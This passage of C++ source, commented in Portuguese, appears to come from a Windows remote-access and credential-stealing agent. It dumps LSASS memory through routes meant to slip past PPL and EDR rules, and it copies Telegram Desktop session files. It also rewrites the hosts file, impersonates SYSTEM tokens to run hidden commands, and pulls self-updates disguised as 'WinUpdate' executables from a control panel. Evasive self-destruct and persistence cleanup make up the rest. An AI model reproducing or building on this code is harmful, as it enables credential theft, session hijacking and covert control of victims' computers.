        GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtResumeProcess"));
    HANDLE target_process = nt_open_lsass(pid, PROCESS_SUSPEND_RESUME);
    std::thread resumer([&]() {
        if (!resume || !target_process) return;
        // Como o WerResume: espera o WerFaultSecure suspender o alvo e entao
        // retoma uma vez. Chamar cedo demais nao ajuda e resume repetido
        // atrapalha a coleta.
        Sleep(5000);
        resume(target_process);
    });
    const DWORD wait = WaitForSingleObject(pi.hProcess, 180000);
    if (wait == WAIT_TIMEOUT) TerminateProcess(pi.hProcess, 1);
    resumer.join();
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    if (target_process) CloseHandle(target_process);
    cleanup();

    unsigned long long size = 0;
    std::string error;
    if (!finalize_lsass_dump(target, size, error)) {
        return result_fail("werfaultsecure: " + error);
    }
    return result_ok("\"method\":\"werfaultsecure\",\"type\":2,\"path\":\"" +
                     json_escape(narrow_utf8(target)) + "\",\"size\":" +
                     std::to_string(size));
}

// ROTA 2 — open direto por syscall (NtOpenProcess, sem OpenProcess de
// userland) e MiniDumpWriteDump no handle resultante. A regra 9E6C observa o
// OpenProcess; se o read tambem estiver barrado no kernel, esta rota falha e o
// operador cai para a ROTA 3 (DPAPI, via comandos credenciais/navegador).
std::string lsass_ntopenprocess(DWORD pid, const std::wstring& target) {
    NTSTATUS status = 0;
    HANDLE process = nt_open_lsass(pid, PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                                   &status);
    if (!process) {
        char text[48] = {};
        std::snprintf(text, sizeof(text), "0x%08lx",
                      static_cast<unsigned long>(status));
        return result_fail(std::string("NtOpenProcess status=") + text);
    }
    HMODULE dbghelp = LoadLibraryW(L"dbghelp.dll");
    if (!dbghelp) {
        CloseHandle(process);
        return result_fail("dbghelp.dll");
    }
    using dump_fn = BOOL(WINAPI*)(HANDLE, DWORD, HANDLE, int, void*, void*, void*);
    const auto dump = reinterpret_cast<dump_fn>(
        GetProcAddress(dbghelp, "MiniDumpWriteDump"));
    if (!dump) {
        CloseHandle(process);
        FreeLibrary(dbghelp);
        return result_fail("MiniDumpWriteDump");
    }
    HANDLE file = CreateFileW(target.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                              FILE_ATTRIBUTE_NORMAL, nullptr);
    bool ok = false;
    if (file != INVALID_HANDLE_VALUE) {
        ok = dump(process, pid, file, 2, nullptr, nullptr, nullptr) != 0;
        CloseHandle(file);
    }
    CloseHandle(process);
    FreeLibrary(dbghelp);
    if (!ok) return result_fail("MiniDumpWriteDump negado (EDR/ASR no read)");
    unsigned long long size = 0;
    std::string error;
    if (!finalize_lsass_dump(target, size, error)) {
        return result_fail("ntopenprocess: " + error);
    }
    return result_ok("\"method\":\"ntopenprocess\",\"path\":\"" +
                     json_escape(narrow_utf8(target)) + "\",\"size\":" +
                     std::to_string(size));
}

std::string op_lsass_dump(const std::string& out_path) {
    std::wstring target = out_path.empty()
                              ? join_path(output_root(), L"lsass.dmp")
                              : widen_utf8(out_path);
    ensure_directory(target.substr(0, target.find_last_of(L"\\/")));

    DWORD lsass_pid = 0;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W entry{};
        entry.dwSize = sizeof(entry);
        if (Process32FirstW(snapshot, &entry)) {
            do {
                if (_wcsicmp(entry.szExeFile, L"lsass.exe") == 0) {
                    lsass_pid = entry.th32ProcessID;
                    break;
                }
            } while (Process32NextW(snapshot, &entry));
        }
        CloseHandle(snapshot);
    }
    if (!lsass_pid) return result_fail("lsass nao encontrado");

    enable_privilege(L"SeDebugPrivilege");

    // 1) WerFaultSecure (WinTcb PPL): fura RunAsPPL e 9E6C em Block.
    const std::string wfs = lsass_werfaultsecure(lsass_pid, target);
    if (wfs.find("\"ok\":true") != std::string::npos) return wfs;

    // 2) NtOpenProcess direto por syscall + MiniDumpWriteDump. Sem OpenProcess.
    DeleteFileW(target.c_str());
    const std::string direct = lsass_ntopenprocess(lsass_pid, target);
    if (direct.find("\"ok\":true") != std::string::npos) return direct;

    // 3) DPAPI e complemento (credenciais de usuario sem LSASS), nao substituto
    // do dump: devolve as duas falhas para o operador escolher a coleta.
    return "{\"ok\":false,\"error\":\"dump negado\",\"werfaultsecure\":" + wfs +
           ",\"ntopenprocess\":" + direct +
           ",\"next\":\"dpapi (cred_candidates/browsers)\"}";
}


// ---------------- interacao com a sessao do alvo
std::string op_msgbox(const std::string& texto, const std::string& titulo) {
    const std::wstring t = widen_utf8(texto.empty() ? "2Players" : texto);
    const std::wstring c = widen_utf8(titulo.empty() ? "Windows" : titulo);
    // em thread: MessageBox bloqueia ate o usuario clicar
    std::thread([t, c]() {
        MessageBoxW(nullptr, t.c_str(), c.c_str(), MB_OK | MB_ICONINFORMATION | MB_TOPMOST);
    }).detach();
    return result_ok();
}

std::string op_clip_set(const std::string& texto) {
    if (!OpenClipboard(nullptr)) return result_fail("clipboard ocupado");
    EmptyClipboard();
    const std::wstring w = widen_utf8(texto);
    HGLOBAL h = GlobalAlloc(GMEM_MOVEABLE, (w.size() + 1) * sizeof(wchar_t));
    if (!h) { CloseClipboard(); return result_fail("GlobalAlloc falhou"); }
    void* p = GlobalLock(h);
    std::memcpy(p, w.c_str(), (w.size() + 1) * sizeof(wchar_t));
    GlobalUnlock(h);
    const bool ok = SetClipboardData(CF_UNICODETEXT, h) != nullptr;
    if (!ok) GlobalFree(h);
    CloseClipboard();
    return ok ? result_ok() : result_fail("SetClipboardData falhou");
}

std::string op_open_url(const std::string& url) {
    if (url.empty()) return result_fail("url vazia");
    const HINSTANCE r = ShellExecuteW(nullptr, L"open", widen_utf8(url).c_str(),
                                      nullptr, nullptr, SW_SHOWNORMAL);
    return (reinterpret_cast<INT_PTR>(r) > 32) ? result_ok() : result_fail("ShellExecuteW falhou");
}


std::string op_wallpaper(const std::string& caminho) {
    if (caminho.empty()) return result_fail("caminho vazio");
    const std::wstring w = widen_utf8(caminho);
    if (GetFileAttributesW(w.c_str()) == INVALID_FILE_ATTRIBUTES) return result_fail("arquivo nao existe");
    if (!SystemParametersInfoW(SPI_SETDESKWALLPAPER, 0, (PVOID)w.c_str(),
                               SPIF_UPDATEINIFILE | SPIF_SENDCHANGE)) {
        return result_fail("SystemParametersInfo falhou");
    }
    return result_ok();
}

std::string op_play_sound(const std::string& caminho) {
    // sem caminho toca o som padrao de alerta do Windows
    const bool ok = caminho.empty()
        ? PlaySoundW(L"SystemAsterisk", nullptr, SND_ALIAS | SND_ASYNC) != FALSE
        : PlaySoundW(widen_utf8(caminho).c_str(), nullptr, SND_FILENAME | SND_ASYNC) != FALSE;
    return ok ? result_ok() : result_fail("PlaySound falhou");
}

// ---------------- energia e sistema
std::string op_power(const std::string& acao) {
    // desligar/reiniciar/logoff: o operador decide; o alvo pode sair do ar
    HANDLE token = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) {
        TOKEN_PRIVILEGES tp = {};
        tp.PrivilegeCount = 1;
        LookupPrivilegeValueW(nullptr, SE_SHUTDOWN_NAME, &tp.Privileges[0].Luid);
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr);
        CloseHandle(token);
    }
    if (acao == "shutdown") {
        return InitiateSystemShutdownExW(nullptr, nullptr, 0, TRUE, FALSE,
                   SHTDN_REASON_MAJOR_OTHER | SHTDN_REASON_MINOR_OTHER) ? result_ok()
                   : result_fail("InitiateSystemShutdownEx falhou");
    }
    if (acao == "reboot") {
        return InitiateSystemShutdownExW(nullptr, nullptr, 0, TRUE, TRUE,
                   SHTDN_REASON_MAJOR_OTHER | SHTDN_REASON_MINOR_OTHER) ? result_ok()
                   : result_fail("InitiateSystemShutdownEx falhou");
    }
    if (acao == "logoff") {
        return ExitWindowsEx(EWX_LOGOFF | EWX_FORCEIFHUNG, 0) ? result_ok()
               : result_fail("ExitWindowsEx falhou");
    }
    if (acao == "hibernate") {
        return SetSuspendState(TRUE, FALSE, FALSE) ? result_ok() : result_fail("SetSuspendState falhou");
    }
    return result_fail("acao invalida (shutdown/reboot/logoff/hibernate)");
}

std::string op_monitor_off() {
    // SC_MONITORPOWER 2 = desliga; a proxima entrada do usuario liga de novo
    SendMessageW(HWND_BROADCAST, WM_SYSCOMMAND, SC_MONITORPOWER, 2);
    return result_ok();
}

std::string op_hosts(const std::string& ip, const std::string& host, bool remover) {
    const std::wstring caminho = L"C:\\Windows\\System32\\drivers\\etc\\hosts";
    std::string atual;
    std::vector<BYTE> bytes;
    if (read_all_bytes(caminho, bytes)) atual.assign(bytes.begin(), bytes.end());
    std::string novo;
    if (remover) {
        std::istringstream in(atual);
        std::string linha;
        while (std::getline(in, linha)) {
            if (linha.find(host) == std::string::npos) novo += linha + "\r\n";
        }
    } else {
        if (ip.empty() || host.empty()) return result_fail("ip/host vazios");
        novo = atual;
        if (!novo.empty() && novo.back() != static_cast<char>(10)) novo += "\r\n";
        novo += ip + " " + host + "\r\n";
    }
    return write_utf8_file(caminho, novo) ? result_ok() : result_fail("sem permissao no hosts");
}


// ---------------- Telegram Desktop (tdata)
std::string op_telegram() {
    // Sessao do Telegram Desktop: copia os arquivos-chave de tdata (nao a
    // pasta inteira: em algumas instalacoes ha reparse/juncoes que travam
    // a copia recursiva).
    wchar_t appdata[MAX_PATH] = {};
    const DWORD n = GetEnvironmentVariableW(L"APPDATA", appdata, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) return result_fail("APPDATA indisponivel");
    const std::wstring origem = std::wstring(appdata) + L"\\Telegram Desktop\\tdata";
    if (GetFileAttributesW(origem.c_str()) == INVALID_FILE_ATTRIBUTES) {
        return result_fail("Telegram Desktop nao encontrado");
    }
    const std::wstring destino = join_path(output_root(), L"telegram_tdata");
    if (!ensure_directory(destino)) return result_fail("nao criei a pasta de destino");
    const wchar_t* chaves[] = {L"key_datas", L"map0", L"map1", L"settingss", L"user_data"};
    std::ostringstream json;
    json << "{\"ok\":true,\"copiados\":[";
    bool primeiro = true;
    int total = 0;
    for (const wchar_t* chave : chaves) {
        const std::wstring de = join_path(origem, chave);
        if (GetFileAttributesW(de.c_str()) == INVALID_FILE_ATTRIBUTES) continue;
        if (!copy_file_if_exists(de, join_path(destino, chave))) continue;
        if (!primeiro) json << ',';
        primeiro = false;
        json << '"' << narrow_utf8(chave) << '"';
        ++total;
    }
    json << "],\"total\":" << total << ",\"destino\":\"";
    for (const char ch : narrow_utf8(destino)) { if (ch == 92 || ch == 34) json << 92; json << ch; }
    json << "\"}";
    return json.str();
}
namespace {
// Chave de verificacao do update: token do assinante (HMAC-SHA256 do EXE).
std::string g_update_key;
}  // namespace

void ops_set_update_key(const std::string& token) { g_update_key = token; }

bool ota_ed25519_valid(const std::vector<unsigned char>& payload,
                       const std::string& signature_b64) {
    if (signature_b64.empty()) return false;
    const std::vector<BYTE> sig = b64_decode(signature_b64);
    if (sig.size() != 64) return false;
    return crypto_ed25519_check(sig.data(), kOtaEd25519Public,
                                payload.data(), payload.size()) == 0;
}

std::string op_self_update(const std::string& url) {
    if (url.rfind("http", 0) != 0) return result_fail("url invalida");

    wchar_t temp_path[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, temp_path);
    const std::wstring staged = std::wstring(temp_path) + L"WinUpdate_" +
                                std::to_wstring(GetTickCount64()) + L".exe";

    // download
    const std::wstring wide_url = widen_utf8(url);
    URL_COMPONENTS parts{};
    parts.dwStructSize = sizeof(parts);
    parts.dwSchemeLength = parts.dwHostNameLength = parts.dwUrlPathLength =
        parts.dwExtraInfoLength = static_cast<DWORD>(-1);
    if (!WinHttpCrackUrl(wide_url.c_str(), 0, 0, &parts)) return result_fail("url invalida");

    const std::wstring host(parts.lpszHostName, parts.dwHostNameLength);
    std::wstring path(parts.lpszUrlPath, parts.dwUrlPathLength);
    // WinHttpCrackUrl separa a query em lpszExtraInfo: sem isso a requisicao
    // perde o ?token= e o painel responde 401 (payload curto -> "download curto")
    if (parts.dwExtraInfoLength > 0 && parts.lpszExtraInfo) {
        path.append(parts.lpszExtraInfo, parts.dwExtraInfoLength);
    }
    const bool secure = parts.nScheme == INTERNET_SCHEME_HTTPS;

    HINTERNET session = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) return result_fail("WinHttpOpen falhou");
    HINTERNET connection = WinHttpConnect(session, host.c_str(), parts.nPort, 0);
    HINTERNET request = connection
        ? WinHttpOpenRequest(connection, L"GET", path.c_str(), nullptr, nullptr, nullptr,
                             secure ? WINHTTP_FLAG_SECURE : 0)
        : nullptr;
    bool ok = false;
    if (request) {
        if (secure) {
            std::string tls_err;
            if (!tls_apply_request(request, &tls_err)) {
                WinHttpCloseHandle(request);
                WinHttpCloseHandle(connection);
                WinHttpCloseHandle(session);
                return result_fail("tls: " + tls_err);
            }
        }
        ok = WinHttpSendRequest(request, nullptr, 0, nullptr, 0, 0, 0) &&
             WinHttpReceiveResponse(request, nullptr);
    }
    if (ok && secure) {
        const std::string pin = tls_pin_from_env();
        if (!pin.empty()) {
            std::string pin_error;
            if (!tls_pin_verify(request, pin, &pin_error)) {
                WinHttpCloseHandle(request);
                WinHttpCloseHandle(connection);
                WinHttpCloseHandle(session);
                return result_fail("pin TLS: " + pin_error);
            }
        }
    }

    std::vector<unsigned char> payload;
    if (ok) {
        DWORD available = 0;
        do {
            available = 0;
            if (!WinHttpQueryDataAvailable(request, &available) || !available) break;
            const size_t offset = payload.size();
            payload.resize(offset + available);
            DWORD read = 0;
            if (!WinHttpReadData(request, payload.data() + offset, available, &read)) break;
            payload.resize(offset + read);
        } while (available > 0);
    }
    // Exigir 200 antes de qualquer coisa: sem isso um 401/404 (pagina de erro)
    // virava "exe" e o agente se substituiria por lixo.
    DWORD status_code = 0;
    DWORD tamanho_status = sizeof(status_code);
    std::string recebida_sig;
    std::string recebida_ed25519;
    if (request) {
        WinHttpQueryHeaders(request,
                            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &status_code,
                            &tamanho_status, WINHTTP_NO_HEADER_INDEX);
        wchar_t sig[256] = {};
        DWORD sig_len = sizeof(sig);
        if (WinHttpQueryHeaders(request, WINHTTP_QUERY_CUSTOM, L"X-2p-Sig", sig, &sig_len,
                                WINHTTP_NO_HEADER_INDEX)) {
            recebida_sig = narrow_utf8(std::wstring(sig));
        }
        wchar_t ed[256] = {};
        DWORD ed_len = sizeof(ed);
        if (WinHttpQueryHeaders(request, WINHTTP_QUERY_CUSTOM, L"X-2p-Ed25519", ed, &ed_len,
                                WINHTTP_NO_HEADER_INDEX)) {
            recebida_ed25519 = narrow_utf8(std::wstring(ed));
        }
    }
    if (request) WinHttpCloseHandle(request);
    if (connection) WinHttpCloseHandle(connection);
    WinHttpCloseHandle(session);

    if (status_code != 200) {
        return std::string("{\"ok\":false,\"error\":\"http_status\",\"status\":") +
               std::to_string(status_code) + "}";
    }
    if (payload.size() < 64 * 1024) return result_fail("download curto");
    // assinatura PE: um HTML de erro com mais de 64 KB nao pode ser aceito
    if (payload.size() < 2 || payload[0] != 'M' || payload[1] != 'Z') {
        return result_fail("nao parece executavel");
    }
    // OTA Ed25519 (RFC 8032): chave publica embutida no agente. A assinatura
    // cobre o arquivo inteiro; sem ela o update nao e aplicado.
    if (!ota_ed25519_valid(payload, recebida_ed25519)) {
        return result_fail("update sem assinatura Ed25519 valida");
    }
    // Assinatura do update: HMAC-SHA256(token do assinante, EXE) no header
    // X-2p-Sig, gerado pelo /x do painel. Sem isso o auto-update aceitava
    // qualquer PE servido por um URL trocado.
    // O Ed25519 acima e a assinatura forte do OTA. O HMAC legado fica apenas
    // para builds antigos que nao tinham a chave publica embutida.
    if (recebida_ed25519.empty() && !g_update_key.empty()) {
        std::vector<BYTE> chave(g_update_key.begin(), g_update_key.end());
        const std::string esperado =
            hmac_sha256_hex(chave, std::string(payload.begin(), payload.end()));
        if (recebida_sig.size() != esperado.size() || recebida_sig != esperado) {
            return result_fail("update sem assinatura valida (X-2p-Sig)");
        }
        wchar_t so_verifica[8] = {};
        if (GetEnvironmentVariableW(L"GRABBER_UPDATE_VERIFY_ONLY", so_verifica, 8) > 0) {
            return "{\"ok\":true,\"verificado\":true}";
        }
    }

    HANDLE file = CreateFileW(staged.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                              FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return result_fail("nao consegui gravar");
    DWORD written = 0;
    WriteFile(file, payload.data(), static_cast<DWORD>(payload.size()), &written, nullptr);
    CloseHandle(file);

    // Aplica com rollback: o processo antigo (este) troca o arquivo, inicia o
    // novo e espera heartbeat. Sem heartbeat em 90 s, volta o binario anterior.
    if (self_update_launch(staged)) {
        // self_update_launch encerra o processo quando sobe o aplicador.
    }
    return result_fail("nao consegui reiniciar");
}

// Remove uma tarefa agendada por COM: sem schtasks.exe, sem processo filho.
bool delete_scheduled_task(const std::wstring& name) {
    ITaskService* service = nullptr;
    ITaskFolder* root = nullptr;
    bool ok = false;
    VARIANT empty;
    VariantInit(&empty);
    if (SUCCEEDED(CoCreateInstance(CLSID_TaskScheduler, nullptr,
                                   CLSCTX_INPROC_SERVER, IID_ITaskService,
                                   reinterpret_cast<void**>(&service))) &&
        service &&
        SUCCEEDED(service->Connect(empty, empty, empty, empty))) {
        BSTR folder = SysAllocString(L"\\");
        if (SUCCEEDED(service->GetFolder(folder, &root)) && root) {
            BSTR label = SysAllocString(name.c_str());
            ok = SUCCEEDED(root->DeleteTask(label, 0));
            SysFreeString(label);
        }
        SysFreeString(folder);
    }
    if (root) root->Release();
    if (service) service->Release();
    return ok;
}

void stop_and_delete_service(const std::wstring& name) {
    SC_HANDLE manager = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!manager) return;
    SC_HANDLE service = OpenServiceW(
        manager, name.c_str(), SERVICE_STOP | DELETE | SERVICE_QUERY_STATUS);
    if (service) {
        SERVICE_STATUS status = {};
        ControlService(service, SERVICE_CONTROL_STOP, &status);
        DeleteService(service);
        CloseServiceHandle(service);
    }
    CloseServiceHandle(manager);
}

void remove_run_values() {
    const wchar_t* keys[] = {
        L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        L"Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
    };
    for (const wchar_t* subkey : keys) {
        HKEY key = nullptr;
        if (RegOpenKeyExW(HKEY_CURRENT_USER, subkey, 0, KEY_SET_VALUE, &key) !=
            ERROR_SUCCESS) {
            continue;
        }
        // o nome desta instalacao + os legados de builds anteriores
        const std::wstring atual = naming::run_value();
        RegDeleteValueW(key, atual.c_str());
        RegDeleteValueW(key, L"SecurityHealthService");
        RegDeleteValueW(key, L"WindowsUpdate");
        RegCloseKey(key);
    }
}

// Autodestruicao: tira tarefa, servico, Run, arquivos e a pasta de coleta,
// e deixa o proprio exe agendado para sumir. Nada de schtasks, nada de log
// de linha de comando: o COM resolve tudo dentro do processo.
// mata todos os processos que rodam do mesmo caminho (resident, agent, keylog)
// menos este. Sem isso o resident religa os filhos depois da limpeza.
void terminate_siblings(const std::wstring& path) {
    if (path.empty()) return;
    const DWORD self = GetCurrentProcessId();
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snapshot, &entry)) {
        do {
            if (entry.th32ProcessID == self || entry.th32ProcessID == 0) continue;
            HANDLE process = OpenProcess(
                PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_TERMINATE, FALSE,
                entry.th32ProcessID);
            if (!process) continue;
            wchar_t image[MAX_PATH] = {};
            DWORD size = MAX_PATH;
            if (QueryFullProcessImageNameW(process, 0, image, &size) &&
                _wcsicmp(image, path.c_str()) == 0) {
                TerminateProcess(process, 0);
            }
            CloseHandle(process);
        } while (Process32NextW(snapshot, &entry));
    }
    CloseHandle(snapshot);
}

// Executa com o token de outro processo (ou do proprio) via
// CreateProcessWithTokenW. Fecha a lacuna de "rodar como": SeImpersonate ja e
// necessario e o agente sobe com ele quando o operador e admin.
namespace {
void habilitar_debug_privilege() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) return;
    LUID luid = {};
    if (LookupPrivilegeValueW(nullptr, L"SeDebugPrivilege", &luid)) {
        TOKEN_PRIVILEGES ajuste = {};
        ajuste.PrivilegeCount = 1;
        ajuste.Privileges[0].Luid = luid;
        ajuste.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(token, FALSE, &ajuste, sizeof(ajuste), nullptr, nullptr);
    }
    CloseHandle(token);
}
}  // namespace

std::string op_token_run(unsigned long pid, const std::string& command) {
    if (command.empty()) return result_fail("comando vazio");
    habilitar_debug_privilege();
    HANDLE processo = pid ? OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid)
                          : GetCurrentProcess();
    if (!processo && pid) {
        processo = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    }
    if (!processo) {
        return std::string("{\"ok\":false,\"error\":\"OpenProcess\",\"win\":") +
               std::to_string(GetLastError()) + "}";
    }
    HANDLE token = nullptr;
    if (!OpenProcessToken(processo, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY,
                          &token)) {
        if (pid) CloseHandle(processo);
        return std::string(XOBF("{\"ok\":false,\"error\":\"OpenProcessToken\",\"win\":")) +
               std::to_string(GetLastError()) + "}";
    }
    HANDLE primario = nullptr;
    const BOOL duplicou = DuplicateTokenEx(token, MAXIMUM_ALLOWED, nullptr,
                                            SecurityImpersonation, TokenPrimary, &primario);
    CloseHandle(token);
    if (pid) CloseHandle(processo);
    if (!duplicou || !primario) {
        return std::string(XOBF("{\"ok\":false,\"error\":\"DuplicateTokenEx\",\"win\":")) +
               std::to_string(GetLastError()) + "}";
    }

    const std::wstring linha = L"cmd.exe /u /c " + widen_utf8(command);
    STARTUPINFOW si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION info = {};
    const BOOL criado = CreateProcessWithTokenW(
        primario, LOGON_WITH_PROFILE, nullptr, const_cast<LPWSTR>(linha.c_str()), CREATE_NO_WINDOW,
        nullptr, nullptr, &si, &info);
    const DWORD erro = GetLastError();
    CloseHandle(primario);
    if (!criado) {
        return std::string(XOBF("{\"ok\":false,\"error\":\"CreateProcessWithTokenW\",\"win\":")) +
               std::to_string(erro) + "}";
    }
    WaitForSingleObject(info.hProcess, 30000);
    DWORD codigo = 0;
    GetExitCodeProcess(info.hProcess, &codigo);
    CloseHandle(info.hProcess);
    CloseHandle(info.hThread);
    return std::string("{\"ok\":true,\"exit\":") + std::to_string(codigo) + "}";
}

// ---------------------------------------------------------------- elevate
// Orquestrador de elevacao (comando "elevate"): o Spooler deixa de ser ponto
// unico. Enumera os vetores disponiveis e tenta os que dao prova local:
//   1) token   - SeDebug/admin -> token SYSTEM de winlogon/services/lsass;
//   2) spooler - SeImpersonate + Spooler -> helper em memoria;
//   3) uac_admin / servico / always_install_elevated - apenas enumerados.
namespace {

std::string token_sid_text(HANDLE token) {
    BYTE buffer[512] = {};
    DWORD tamanho = 0;
    if (!GetTokenInformation(token, TokenUser, buffer, sizeof(buffer), &tamanho)) return {};
    auto* usuario = reinterpret_cast<TOKEN_USER*>(buffer);
    LPWSTR texto = nullptr;
    if (!ConvertSidToStringSidW(usuario->User.Sid, &texto)) return {};
    std::string out = narrow_utf8(std::wstring(texto));
    LocalFree(texto);
    return out;
}

std::string token_integrity_text(HANDLE token) {
    BYTE buffer[256] = {};
    DWORD tamanho = 0;
    if (!GetTokenInformation(token, TokenIntegrityLevel, buffer, sizeof(buffer), &tamanho)) return {};
    auto* label = reinterpret_cast<TOKEN_MANDATORY_LABEL*>(buffer);
    const DWORD nivel = *GetSidSubAuthority(
        label->Label.Sid,
        static_cast<DWORD>(*GetSidSubAuthorityCount(label->Label.Sid) - 1));
    return "S-1-16-" + std::to_string(nivel);
}

bool token_has_privilege(HANDLE token, const wchar_t* nome) {
    LUID luid = {};
    if (!LookupPrivilegeValueW(nullptr, nome, &luid)) return false;
    PRIVILEGE_SET conjunto = {};
    conjunto.PrivilegeCount = 1;
    conjunto.Control = PRIVILEGE_SET_ALL_NECESSARY;
    conjunto.Privilege[0].Luid = luid;
    BOOL tem = FALSE;
    return PrivilegeCheck(token, &conjunto, &tem) != FALSE && tem != FALSE;
}

bool token_is_elevated(HANDLE token) {
    TOKEN_ELEVATION elevacao = {};
    DWORD tamanho = sizeof(elevacao);
    if (!GetTokenInformation(token, TokenElevation, &elevacao, sizeof(elevacao), &tamanho)) {
        return false;
    }
    return elevacao.TokenIsElevated != 0;
}

bool token_in_admin_group(HANDLE token) {
    SID_IDENTIFIER_AUTHORITY nt = SECURITY_NT_AUTHORITY;
    PSID administradores = nullptr;
    if (!AllocateAndInitializeSid(&nt, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                  DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0,
                                  &administradores)) {
        return false;
    }
    // TokenGroups em vez de CheckTokenMembership: num token filtrado por UAC
    // o grupo dos administradores vem como USE_FOR_DENY_ONLY e CheckTokenMembership
    // devolve FALSE, mesmo o usuario podendo elevar via UAC.
    DWORD tamanho = 0;
    GetTokenInformation(token, TokenGroups, nullptr, 0, &tamanho);
    bool membro = false;
    if (tamanho > 0) {
        std::vector<BYTE> buffer(tamanho);
        if (GetTokenInformation(token, TokenGroups, buffer.data(), tamanho, &tamanho)) {
            auto* grupos = reinterpret_cast<TOKEN_GROUPS*>(buffer.data());
            for (DWORD i = 0; i < grupos->GroupCount; ++i) {
                if (EqualSid(grupos->Groups[i].Sid, administradores)) {
                    membro = true;
                    break;
                }
            }
        }
    }
    FreeSid(administradores);
    return membro;
}

bool service_is_running(const wchar_t* nome) {
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return false;
    bool rodando = false;
    SC_HANDLE servico = OpenServiceW(scm, nome, SERVICE_QUERY_STATUS);
    if (servico) {
        SERVICE_STATUS_PROCESS estado = {};
        DWORD tamanho = 0;
        if (QueryServiceStatusEx(servico, SC_STATUS_PROCESS_INFO,
                                 reinterpret_cast<LPBYTE>(&estado), sizeof(estado),
                                 &tamanho)) {
            rodando = estado.dwCurrentState == SERVICE_RUNNING ||
                      estado.dwCurrentState == SERVICE_START_PENDING;
        }
        CloseServiceHandle(servico);
    }
    CloseServiceHandle(scm);
    return rodando;
}

struct token_proof {
    bool ok = false;
    bool sam = false;
    DWORD pid = 0;
    std::string processo;
};

token_proof steal_system_token_proof() {
    token_proof prova;
    enable_privilege(L"SeDebugPrivilege");
    HANDLE instantaneo = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (instantaneo == INVALID_HANDLE_VALUE) return prova;
    PROCESSENTRY32W entrada = {};
    entrada.dwSize = sizeof(entrada);
    if (Process32FirstW(instantaneo, &entrada)) {
        do {
            if (entrada.th32ProcessID == 0 ||
                entrada.th32ProcessID == GetCurrentProcessId()) {
                continue;
            }
            HANDLE processo = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE,
                                          entrada.th32ProcessID);
            if (!processo) continue;
            HANDLE token = nullptr;
            bool achou = false;
            if (OpenProcessToken(processo, TOKEN_QUERY | TOKEN_DUPLICATE, &token)) {
                if (token_sid_text(token) == "S-1-5-18") {
                    HANDLE imper = nullptr;
                    if (DuplicateTokenEx(token, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_IMPERSONATE,
                                         nullptr, SecurityImpersonation, TokenImpersonation,
                                         &imper)) {
                        if (SetThreadToken(nullptr, imper)) {
                            std::string sid_thread;
                            bool sam = false;
                            HANDLE token_thread = nullptr;
                            if (OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, TRUE,
                                                &token_thread)) {
                                sid_thread = token_sid_text(token_thread);
                                CloseHandle(token_thread);
                            }
                            HKEY seguranca = nullptr;
                            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                                              L"SECURITY\\Policy\\PolAdtEv", 0, KEY_READ,
                                              &seguranca) == ERROR_SUCCESS) {
                                sam = true;
                                RegCloseKey(seguranca);
                            }
                            RevertToSelf();
                            if (sid_thread == "S-1-5-18") {
                                prova.ok = true;
                                prova.sam = sam;
                                prova.pid = entrada.th32ProcessID;
                                prova.processo = narrow_utf8(entrada.szExeFile);
                                achou = true;
                            }
                        }
                        CloseHandle(imper);
                    }
                }
                CloseHandle(token);
            }
            CloseHandle(processo);
            if (achou) break;
        } while (Process32NextW(instantaneo, &entrada));
    }
    CloseHandle(instantaneo);
    return prova;
}

struct service_scan {
    int total = 0;
    std::string nomes;
};

service_scan scan_writable_services() {
    service_scan resultado;
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr,
                                   SC_MANAGER_CONNECT | SC_MANAGER_ENUMERATE_SERVICE);
    if (!scm) return resultado;
    DWORD necessario = 0;
    DWORD quantidade = 0;
    DWORD retomar = 0;
